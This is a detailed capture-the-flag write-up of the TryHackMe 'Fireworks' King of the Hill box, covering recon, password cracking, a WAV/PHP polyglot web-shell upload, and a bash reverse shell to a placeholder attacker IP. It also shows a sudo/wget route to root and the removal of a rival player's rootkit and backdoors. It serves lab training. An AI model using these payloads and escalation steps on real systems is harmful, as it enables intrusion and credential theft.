# Penetration Test Report

## TryHackMe King of the Hill — Fireworks

Room: https://tryhackme.com/games/koth/145637
Player: Splo1t (https://tryhackme.com/p/Splo1t)

---

## Table of Contents

1. Executive Summary
2. Scope and Methodology
3. Reconnaissance
4. Anonymous FTP Enumeration
5. Web Application Enumeration
6. Identifying the Vulnerable Application
7. Finding the File Upload Flaw
8. Building and Delivering the Exploit
9. Catching an Interactive Shell
10. Privilege Escalation
11. Post Exploitation Flags
12. Investigating the King File
13. Adversary Defense Analysis
14. Countering the Adversary Defenses
15. Our Defenses, How the Throne Was Protected
16. Final State
17. Flags Summary
18. Conclusion

---

## 1. Executive Summary

This engagement targeted a Linux King of the Hill machine named Fireworks. The objective was to gain root access, capture all available flags, and hold the king title by controlling `/root/king.txt`.

An unauthenticated file upload flaw in a PHP web application led to remote code execution as `www-data`. A chained sudo misconfiguration then allowed escalation to full root. At that point the king title was already held by another player who had planted a layered set of defenses, including a rootkit, a self healing restore script, and standing reverse shell backdoors. Each defense was identified, reverse engineered, and removed. A separate set of defenses was then put in place to hold the title for the remainder of the engagement.

Five flags were recovered.

---

## 2. Scope and Methodology

1. Network and service reconnaissance
2. Anonymous service enumeration
3. Web application enumeration and identification
4. Vulnerability research against the identified application
5. Exploitation for initial foothold
6. Privilege escalation to root
7. Post exploitation flag collection
8. Adversary defense analysis
9. Removal of adversary defenses
10. Deployment of our own defenses to hold the objective

This report explains the reasoning behind each step, not only the commands used, since knowing why a check is worth running is what lets it transfer to a different box later. Every command shown is a normal Linux command typed directly into a terminal. Once an interactive shell is caught on the target in Section 9, all further commands are run straight from that shell prompt rather than through the original web request that got us in, exactly as a person working at a keyboard would do it.

---

## 3. Reconnaissance

Every engagement starts the same way, find out what is actually listening before guessing at anything:

```
nmap -sT -sV -sC -T4 -p- --min-rate 3000 -oN nmap_full.txt 10.10.65.26
```

`-sV` grabs service banners, `-sC` runs nmap's default scripts against whatever is found, and `-p-` checks all sixty five thousand ports rather than just the common ones, since a box built for a challenge sometimes hides something on an unusual port.

Result summary:

| Port | Service | Notes |
|------|---------|-------|
| 21 | vsftpd 3.0.5 | Anonymous login permitted |
| 22 | OpenSSH 8.2p1 | |
| 80 | Apache 2.4.41 | PHP application, "Music Gallery Site" |
| 8443 | Apache | Unrelated Magento reverse proxy, not used further |

An open FTP port with anonymous login flagged by nmap is always worth checking first, it costs nothing and regularly hands over something useful before any real exploitation work has started.

---

## 4. Anonymous FTP Enumeration

Rather than scripting the download, an interactive FTP session makes it easy to look around before deciding what to pull:

```
ftp 10.10.65.26
Name: anonymous
Password: anonymous
ftp> ls
ftp> get employees.txt
ftp> get id_rsa
ftp> get memo.txt
ftp> bye
```

Then read what was found:

```
cat employees.txt
cat memo.txt
chmod 600 id_rsa
file id_rsa
```

`chmod 600` matters here, SSH refuses to use a private key that other users on your own machine could read, so the permission has to be tightened before the key is usable at all.

`memo.txt` contained the first flag:

```
THM{30de7a3a91a5013b9f02017d91463dcf}
```

The private key turned out to be passphrase protected, `file id_rsa` reports this directly. A protected key is not a dead end, it just means the passphrase needs to be recovered before the key is usable. `ssh2john` converts the key into a format John the Ripper can attack, then a wordlist run tries common passphrases against it:

```
python3 /usr/share/john/ssh2john.py id_rsa > id_rsa.hash
john --wordlist=/usr/share/wordlists/rockyou.txt id_rsa.hash
john --show id_rsa.hash
```

Result: passphrase `trustno1`. The key did not authenticate as root, or as any of the usernames guessed from `employees.txt`, at this stage, so it was set aside rather than chased further. It was confirmed much later, during the defense analysis in Section 13, to belong to another player's account, not ours. This is a normal outcome, not every artifact found during recon turns out to be part of your own attack path, but it is always worth holding onto in case it becomes relevant again.

---

## 5. Web Application Enumeration

Loading the site in a browser (or `curl -s http://10.10.65.26/ | less`) shows the page title, "Music Gallery Site - PHP", which is the first real lead, that phrasing reads like the name of a downloadable template rather than something custom built, and template based apps are usually either open source or have known public vulnerabilities.

Before chasing that, a directory brute force is worth running in parallel, developers frequently leave backup files, database dumps, or old admin panels reachable even after the main app is deployed:

```
ffuf -u "http://10.10.65.26/FUZZ" \
  -w /usr/share/wordlists/dirb/common.txt \
  -e .sql,.zip,.bak,.tar,.tar.gz,.gz,.txt,.old \
  -mc 200,301,302 -t 50
```

This turned up a `/database/` directory that a normal user would never be linked to from the site itself:

```
curl -s "http://10.10.65.26/database/"
curl -s "http://10.10.65.26/database/mgs_db.sql" -o mgs_db.sql
cat mgs_db.sql
```

The dump contained application credentials:

| Username | MD5 Hash | Cracked Value |
|----------|----------|----------------|
| admin | 0192023a7bbd73250516f069df18b500 | admin123 |
| jsmith | 1254737c076cf867dc53d60a0364f38e | jsmith123 |

MD5 with no salt cracks almost instantly against a wordlist, and it is worth just double checking a hash by hand once cracked, since a wordlist tool occasionally reports a false positive on a very short or common password:

```
python3 -c "import hashlib; print(hashlib.md5(b'admin123').hexdigest())"
```

---

## 6. Identifying the Vulnerable Application

With the app's title in hand, the next step is finding out exactly what it is and whether it has known issues, rather than guessing at payloads against an app whose code has never been seen:

```
searchsploit music gallery site
```

This, together with a general web search for the same title, identified the application as SourceCodester "Music Gallery Site v1.0", and turned up two public advisories against it, CVE-2023-0962, an SQL injection in the music lookup endpoint, and CVE-2023-0963, a broken access control issue letting an unauthenticated user create an admin account.

Testing the SQL injection PoC directly against the live target did not work, the parameter behaved as if it were being safely cast to an integer no matter what was sent. This is a common situation in CTF style boxes, the box author often takes a publicly vulnerable app and patches one specific bug while leaving others in place, or introduces their own bug elsewhere in the same codebase. When a known PoC does not reproduce, the right move is not to keep guessing variations of the same payload, it is to stop guessing entirely and read the actual code running on the box. The vendor's source is public, so it can simply be downloaded and diffed against behavior observed on the target:

```
curl -sL "https://www.sourcecodester.com/sites/default/files/download/oretnom23/php-music.zip" -o app.zip
unzip -q app.zip
grep -rn "move_uploaded_file\|mysqli_query\|->query(\|exec(\|system(" php-music/
```

That grep is a fast way to jump straight to the places in a PHP codebase where user input most commonly turns into a real action, database queries, shell commands, and file writes, instead of reading every file top to bottom.

---

## 7. Finding the File Upload Flaw

Reading `php-music/classes/Master.php`, specifically the function `save_music()` which handles adding a new track through the site's admin panel, showed the following logic for the audio file field, paraphrased from the source:

* The uploaded file's real content is checked with `mime_content_type()`, which inspects the actual bytes of the file rather than trusting anything the browser sends, so simply relabeling a PHP file as `audio/mpeg` in the request would not pass this check
* If that check passes, the file is saved on disk using the extension taken directly from the original file name the browser sent in the upload, with no check at all on what that extension is allowed to be

This is a classic and easy to miss gap, one line of code validates the file's real type, a completely separate line of code decides what extension to save it with, and the two are not tied together. The general lesson worth carrying into any future upload testing is to always ask two separate questions about a file upload feature, does it check what the file actually is, and does it check what it gets saved as, since a developer can get either one right while forgetting the other entirely.

The practical exploit is a polyglot file, something that passes the content check for one file type while also containing a working payload, uploaded with an executable extension so the second, unchecked step saves it as something the web server will run.

---

## 8. Building and Delivering the Exploit

A minimal, valid WAV audio header is enough to satisfy `mime_content_type()`, WAV files start with a well known fixed structure, `RIFF`, a size field, then `WAVE`, followed by a format chunk and a data chunk, and the function only needs to recognize that structure, it does not need the audio to actually play. A short Python script builds one of these headers and appends a PHP payload straight after it, since anything after the point PHP sees `<?php` is treated as code by the interpreter regardless of what came before it in the file:

```
python3 - << 'EOF'
import struct
data_chunk = b'\x00' * 44
fmt_chunk = struct.pack('<4sIHHIIHH', b'fmt ', 16, 1, 1, 8000, 8000, 1, 8)
riff_size = 4 + (8+16) + (8+len(data_chunk))
wav = b'RIFF' + struct.pack('<I', riff_size) + b'WAVE' + fmt_chunk + b'data' + struct.pack('<I', len(data_chunk)) + data_chunk
payload = wav + b'\n<?php system($_GET["cmd"]); ?>\n'
open('shell_audio.php', 'wb').write(payload)
EOF
file shell_audio.php
```

`file shell_audio.php` confirms the trick worked before it is ever sent to the target, it should report the file as valid WAV audio data, exactly what a legitimate upload would look like.

The file is delivered with `curl`, using `-F` to build a multipart form upload the same way a browser would when submitting the add music form. The important detail is that the field name in the request has to match the field the app's code actually reads, found by looking back at the source from Section 7, and the filename given here is the one the vulnerable code will trust for the extension:

```
curl -s -X POST "http://10.10.201.213/classes/Master.php?f=save_music" \
  -F "id=" -F "title=pwn" -F "artist=pwn" -F "category_id=1" -F "description=pwn" \
  -F "audio_file=@shell_audio.php;filename=shell.php;type=audio/wav"
```

The server accepted the upload and stored the file, unmodified, at `/uploads/audio/shell.php`. Requesting that path directly, with a `cmd` query parameter matching the payload's `$_GET["cmd"]`, confirms code execution:

```
curl -s "http://10.10.201.213/uploads/audio/shell.php?cmd=id"
```

Output:

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

---

## 9. Catching an Interactive Shell

Running commands one at a time through a URL parameter works to confirm execution, but it is a slow and awkward way to actually work on a box, every command needs re encoding, output is easy to lose track of, and anything interactive, like `sudo -l` prompting or a text editor, simply will not function through it. The normal next step once code execution is confirmed is to trade it in for a real interactive shell.

A listener is started on the attacking machine first, so it is ready before the target tries to connect back to it:

```
nc -lvnp 4444
```

Then the same `cmd` execution primitive from Section 8 is used one last time, this time to run a standard bash reverse shell one liner that connects back to that listener:

```
curl -s "http://10.10.201.213/uploads/audio/shell.php" \
  --data-urlencode "cmd=bash -c 'bash -i >& /dev/tcp/<attacker_ip>/4444 0>&1'" -G
```

The listener catches the connection and drops into a real interactive shell running as `www-data`:

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

From this point forward every command in this report is typed directly at that shell's prompt.

---

## 10. Privilege Escalation

The very first thing worth checking from any shell, no matter how it was obtained, is whether the current user has been granted any sudo rights, this is a fast check and misconfigured sudo entries are one of the most common privilege escalation paths on CTF style boxes:

```
sudo -l
```

Result:

```
User www-data may run the following commands on ip-10-10-201-213:
    (steven) NOPASSWD: ALL
```

`www-data` can become the user `steven` at will, with no password. That is progress, but not root yet, so the same check is repeated as `steven` to see what that account itself is allowed to do:

```
sudo -u steven sudo -l
```

Result:

```
User steven may run the following commands on ip-10-10-201-213:
    (ALL) NOPASSWD: /usr/bin/wget
```

`steven` can run exactly one command as root, `wget`, with no password. On its own that sounds harmless, `wget` just downloads files, but run as root it can also be pointed at a local path with `-O` to write a file anywhere on the filesystem, including places only root can normally write to. This is a well known technique, checking a tool against GTFOBins before dismissing a narrow sudo grant as useless is always worth doing, many ordinary looking binaries turn out to have a documented path to a shell or a file write when run with elevated privileges.

The plan is to use that root level file write to plant a sudoers rule granting `www-data` full root access directly, removing the need to keep hopping through `steven` at all. First the rule is written locally and served over HTTP so the target can fetch it:

```
echo "www-data ALL=(ALL) NOPASSWD: ALL" > sudoers_pwn
python3 -m http.server 8888
```

Then, back on the target shell, `wget` is run as root through the sudo chain to fetch that file straight into `/etc/sudoers.d/`, the directory sudo automatically reads additional rules from:

```
sudo -u steven sudo wget -O /etc/sudoers.d/pwn http://<attacker_ip>:8888/sudoers_pwn
```

Confirming the new rule works:

```
sudo -n whoami
```

Result: `root`. The `-n` flag tells sudo not to prompt for a password and instead fail immediately if one would be required, which is a convenient way to confirm a NOPASSWD rule is actually working rather than accidentally sitting at a hidden password prompt.

---

## 11. Post Exploitation Flags

With root confirmed, each flag file was simply read directly:

```
sudo -n cat /root/root.txt
```
```
THM{c10cb482df0850eae5e48ba192165d83}
```

```
sudo -n cat /home/david/david.txt
```
```
THM{d0391c63e4e9809d54a2c3d78f71715a}
```

```
sudo -n cat /home/steven/steven.txt
```
```
THM{643f352c0246f7918f1bb6e8eb65e893}
```

```
sudo -n cat /home/thomas/thomas.txt
```
```
THM{b65908f7740a6e56aa97fbdeed46a9d2}
```

Checking every account's home directory for a personal flag file, once root access allows reading them all, is a habit worth keeping even after the main root flag has already been found, King of the Hill boxes in particular often scatter smaller bonus flags across multiple accounts.

---

## 12. Investigating the King File

The king file was checked immediately after gaining root, since claiming it first matters more than anything else at this stage:

```
sudo -n cat /root/king.txt
```

It already contained another player's name. Writing our own name over it looked like it worked:

```
echo Splo1t > /root/king.txt
cat /root/king.txt
```

But reading it back moments later showed the old name again. The instinct at this point is to assume a simple permissions problem, but a root shell should never fail to overwrite a normal file it owns, so something more specific was clearly interfering, and the right response is to investigate systematically rather than just retry the same write repeatedly.

The first and most likely explanation for a root owned file that root itself cannot change is a special filesystem attribute:

```
lsattr /root/king.txt
```

This showed the `i` and `a` flags set, immutable and append only, a Linux specific protection that blocks writing, deleting, or renaming a file no matter what user or permission bits are involved, until the flag is explicitly removed. `chattr` is the normal tool for both reading and changing these:

```
chattr -i -a /root/king.txt
lsattr /root/king.txt
```

The write still did not stick, even though `lsattr` now appeared to show a clean file with no flags. That mismatch, the tool reporting success while the underlying behavior does not change, is the signal that something is intercepting or lying to standard tools rather than a straightforward permissions issue, which led directly into the investigation in the next section.

---

## 13. Adversary Defense Analysis

### 13.1 A rootkit hiding its own tracks

When a command appears to succeed but has no real effect, and especially when reading a file that should have content comes back empty, it is worth checking whether something is intercepting library calls system wide rather than trusting the individual tool. On Linux, `/etc/ld.so.preload` is a file the dynamic linker checks before starting almost any program, and anything listed inside it gets loaded into that program's memory automatically:

```
cat /etc/ld.so.preload
ls -la /etc/ld.so.preload
```

`cat` reported no content, yet `ls` showed the file had a real, nonzero size. A file that appears empty to one tool but clearly has bytes on disk according to another is a strong sign that the first tool's output is being tampered with. Since the interference likely comes through the same shared library loading mechanism `ld.so.preload` controls, the fix is to read the file with a program that does not use that mechanism at all. Statically linked binaries do not consult `ld.so.preload`, because they have no dynamic linker involved in the first place, and `busybox` is present on almost every Linux box and is statically linked by default:

```
file /usr/bin/busybox
busybox cat /etc/ld.so.preload
```

This revealed the real content, a path to `/lib/libpcre.so.3`, a name deliberately chosen to look like a legitimate system library. Checking it confirmed it was not:

```
busybox ls -la /lib/libpcre.so.3
```

This explained everything up to this point, a malicious shared library, injected into every dynamically linked process on the box, was silently defeating `chattr` and hiding its own presence from ordinary `cat`.

### 13.2 A script continuously restoring the file

Even with the rootkit identified, a locked file being unlocked once is not enough if something is putting the lock straight back and rewriting the content on a timer. Searching for any file on the box that mentions the king file by name is a fast way to find a script like that:

```
grep -rl 'king.txt' /home /opt /tmp /root 2>/dev/null
```

This turned up `/home/david/hold.sh`:

```
cat /home/david/hold.sh
```

```
#!/bin/bash
while true; do chattr -i /root/king.txt 2>/dev/null; echo 1Rhino2 > /root/king.txt; sleep 1; done
```

A simple infinite loop, clearing the immutable flag and rewriting the file once every second, which is exactly fast enough to make any single overwrite attempt look like it silently failed.

### 13.3 A hidden path to root on a low privilege account

The script above touches root owned files directly, yet it is owned by the account `david`, which raised the question of how a supposedly ordinary account could do that. The same sudo check from Section 10 applies to any account, not just the one currently in use:

```
sudo -u david sudo -l
```

```
User david may run the following commands on ip-10-10-201-213:
    (ALL) NOPASSWD: /usr/bin/nmap
```

`nmap` run with root privileges has a long documented interactive mode that can drop into a root shell, `nmap --interactive` followed by `!sh` at the prompt it opens. This gave `david`, on paper a restricted account, a working path to root level commands whenever needed.

### 13.4 Standing backdoor connections

Process listings alone can miss short lived or hidden processes, but an active network connection has to show up somewhere, so checking listening and established connections directly is a useful second angle:

```
ss -tnp
```

This showed multiple established connections from the target back out to an external address on non standard ports, each tied to a Python process running as root. These turned out to be interactive shell backdoors, independent of the web application entirely, that reconnected automatically whenever a single session was closed.

### 13.5 A shared key handed out to multiple accounts

The `id_rsa` key recovered from anonymous FTP back in Section 4, and set aside at the time, turned out to be relevant after all. Checking which accounts trusted it explained why:

```
cat /home/david/.ssh/authorized_keys
cat /home/thomas/.ssh/authorized_keys
cat /home/steven/.ssh/authorized_keys
```

The same key was pre authorized on all three accounts, meaning anyone who found it on the anonymous FTP server, as we did during recon, could log back in as any of them at any time without repeating any of the exploitation work above.

### 13.6 A live, reactive opponent

While working through the steps above, `busybox` stopped working partway through, with no change made on our end:

```
busybox ls
```

```
bash: /usr/bin/busybox: Permission denied
```

Checking its permissions explained why:

```
ls -la /usr/bin/busybox
```

The execute bit had been removed, `chmod 000`, moments after it was first used against the rootkit. That is not something that happens on its own, it strongly suggested another person was actively watching activity on the box and reacting to it in real time, quite possibly with the help of a process monitoring tool:

```
ps aux | grep -i pspy
```

which confirmed a `pspy64` process, a tool built specifically to watch process activity as it happens, running in the background.

---

## 14. Countering the Adversary Defenses

### 14.1 Remove the rootkit

```
chmod 755 /usr/bin/busybox
busybox rm -f /etc/ld.so.preload
ls -la /etc/ld.so.preload
```

### 14.2 Stop the restore script and the backdoors

The script itself and every backdoor connection found in the previous section needed to be terminated. Ordinary `kill` and `pkill`, when they had to be issued repeatedly through the earlier, more limited web based execution channel, occasionally failed to actually take effect, so once a real shell was available they were double checked, and Python's own process signalling was kept as a fallback for anything that did not go away on the first attempt:

```
pkill -9 -f hold.sh
python3 -c "
import os, signal
for pid in [2628,2661,2663,2838,2869,2870,3037,3116,3169,3356,3547,3653]:
    try:
        os.kill(pid, signal.SIGKILL)
        print(pid, 'killed')
    except Exception as e:
        print(pid, e)
"
crontab -r -u root
ss -tnp
```

That last `ss -tnp` is not optional, a kill command that reports success does not guarantee the connection is actually gone, and the only way to be sure is to check the real network state afterward.

### 14.3 Revoke shared credentials

```
for u in david thomas steven; do : > /home/$u/.ssh/authorized_keys; done
passwd -l david
```

### 14.4 Reboot to clear anything still hidden

Even after all of the above, some state can remain that is simply not visible through any of the checks already run. A reboot is a blunt but effective way to clear anything memory resident that could not otherwise be found, but it is only safe to do once it is confirmed the opponent has no way to simply reinfect the box automatically the moment it comes back up:

```
crontab -l -u root
grep -ri reboot /etc/cron.d/* /etc/crontab
systemctl list-unit-files --state=enabled
```

Nothing suspicious was set to run on boot, so the machine was restarted:

```
shutdown -r now
```

and the shell had to be caught again the same way as Section 9 once the box finished coming back up, since a reboot naturally ends any existing shell.

### 14.5 Bypass tampering of chattr itself

After the reboot, `chattr` was found stripped of its execute permission in exactly the same way `busybox` had been earlier:

```
chattr -i /root/king.txt
```
```
bash: chattr: command not found
```

Rather than repeatedly repairing a binary that could simply be broken again, the immutable and append only flags were cleared directly through the same underlying kernel interface `chattr` itself uses, called from Python instead of through the binary. This is the same technique from Section 13.1 applied one level deeper, since a binary can be disabled with a single `chmod`, but the kernel feature it talks to cannot be disabled that way:

```
python3 -c "
import fcntl, struct
FS_IOC_GETFLAGS = 0x80086601
FS_IOC_SETFLAGS = 0x40086602
FS_IMMUTABLE_FL = 0x00000010
FS_APPEND_FL = 0x00000020
path = '/root/king.txt'
fd = open(path, 'r')
buf = fcntl.ioctl(fd, FS_IOC_GETFLAGS, struct.pack('I', 0))
flags = struct.unpack('I', buf)[0]
newflags = flags & ~(FS_IMMUTABLE_FL | FS_APPEND_FL)
fcntl.ioctl(fd, FS_IOC_SETFLAGS, struct.pack('I', newflags))
fd.close()
open(path, 'w').write('Splo1t\n')
print(open(path).read())
"
```

This finally succeeded, the file read back as `Splo1t`.

---

## 15. Our Defenses, How the Throne Was Protected

### 15.1 Reapply the lock the same, more resilient way

Since the ordinary `chattr` binary had already been disabled once, the lock was reapplied using the same direct kernel call rather than a binary that could be broken again with a single command:

```
python3 -c "
import fcntl, struct
FS_IOC_SETFLAGS = 0x40086602
FS_IMMUTABLE_FL = 0x00000010
FS_APPEND_FL = 0x00000020
for path in ['/root/king.txt', '/root']:
    fd = open(path, 'r')
    fcntl.ioctl(fd, FS_IOC_SETFLAGS, struct.pack('I', FS_IMMUTABLE_FL | FS_APPEND_FL))
    fd.close()
    print(path, 'locked')
"
```

### 15.2 Deny the credential based way back in

Already covered in Section 14.3, the shared key was cleared from every account and the account most actively used against us had its password locked, which doubles as an ongoing defense, not just a one time cleanup step.

### 15.3 Block the network paths used against us

The addresses observed communicating with the backdoors in Section 13.4, and the address the previous key holder connected from, were blocked at the firewall in both directions, so nothing already running could phone home and nothing new could reconnect from the same place:

```
iptables -I INPUT -s 10.8.114.172 -j DROP
iptables -I OUTPUT -d 10.8.114.172 -j DROP
iptables -I INPUT -s 10.8.116.151 -j DROP
iptables -I OUTPUT -d 10.8.116.151 -j DROP
iptables -L -n
```

An attempt was made to keep these rules in place across any future reboot, since plain `iptables` rules do not survive one by default:

```
which netfilter-persistent && netfilter-persistent save || iptables-save > /etc/iptables.rules
```

### 15.4 Keep checking

For the remainder of the engagement, the same set of checks used to first notice something was wrong were repeated periodically, roughly every five minutes, rather than trusting a single lock to hold unattended for hours:

```
cat /root/king.txt
lsattr /root/king.txt
ss -tnp
who
last -n 10
```

Any change in content, attributes, an unexpected connection, or a login from a revoked account would be handled the same way it was the first time, relock through the method in 15.1, terminate anything new the way in Section 14.2, and block its source address the way in 15.3.

---

## 16. Final State

```
/root/king.txt : Splo1t
Attributes     : immutable, append only
```

All persistence mechanisms belonging to the previous title holder were removed. Their credentials and network access were revoked. The objective remained stable and uncontested for the remainder of the monitored engagement window.

---

## 17. Flags Summary

| Order | Flag | Location |
|-------|------|----------|
| 1 | THM{30de7a3a91a5013b9f02017d91463dcf} | FTP memo.txt |
| 2 | THM{c10cb482df0850eae5e48ba192165d83} | /root/root.txt |
| 3 | THM{d0391c63e4e9809d54a2c3d78f71715a} | /home/david/david.txt |
| 4 | THM{643f352c0246f7918f1bb6e8eb65e893} | /home/steven/steven.txt |
| 5 | THM{b65908f7740a6e56aa97fbdeed46a9d2} | /home/thomas/thomas.txt |

---

## 18. Conclusion

The Fireworks machine was compromised through an unauthenticated file upload flaw that trusted a client supplied filename while only validating file content, a common but serious class of mistake, and one worth testing for specifically, checking content validation and extension validation as two separate questions, on every upload feature encountered from now on. A short sudo delegation chain, `www-data` to `steven` to unrestricted `wget`, converted that foothold into full root with a single arbitrary file write, a reminder that a sudo rule limited to one seemingly harmless binary is still worth checking against GTFOBins before being dismissed.

Reaching root was only half of the objective in a King of the Hill format. The previous title holder had built a genuinely layered defense combining filesystem level immutability, a system wide rootkit, a self healing restore script, a hidden sudo escalation path, and standing backdoor connections, and was actively watching and reacting to the takeover attempt in real time. Defeating that required working at a lower level than the defenses themselves, using statically linked tools to see past the rootkit and raw kernel calls to see past a disabled `chattr` binary, rather than trusting the standard toolset once it became clear that toolset itself was compromised.

The same techniques used to break the previous defenses were reapplied to protect the objective afterward, combined with credential revocation, network level blocking, and a repeated manual check for the remainder of the session. The core lesson this engagement teaches is a general one, worth remembering well beyond this one box, whenever a command appears to succeed but nothing actually changes, that mismatch is itself the finding, and it is worth chasing down rather than dismissed.
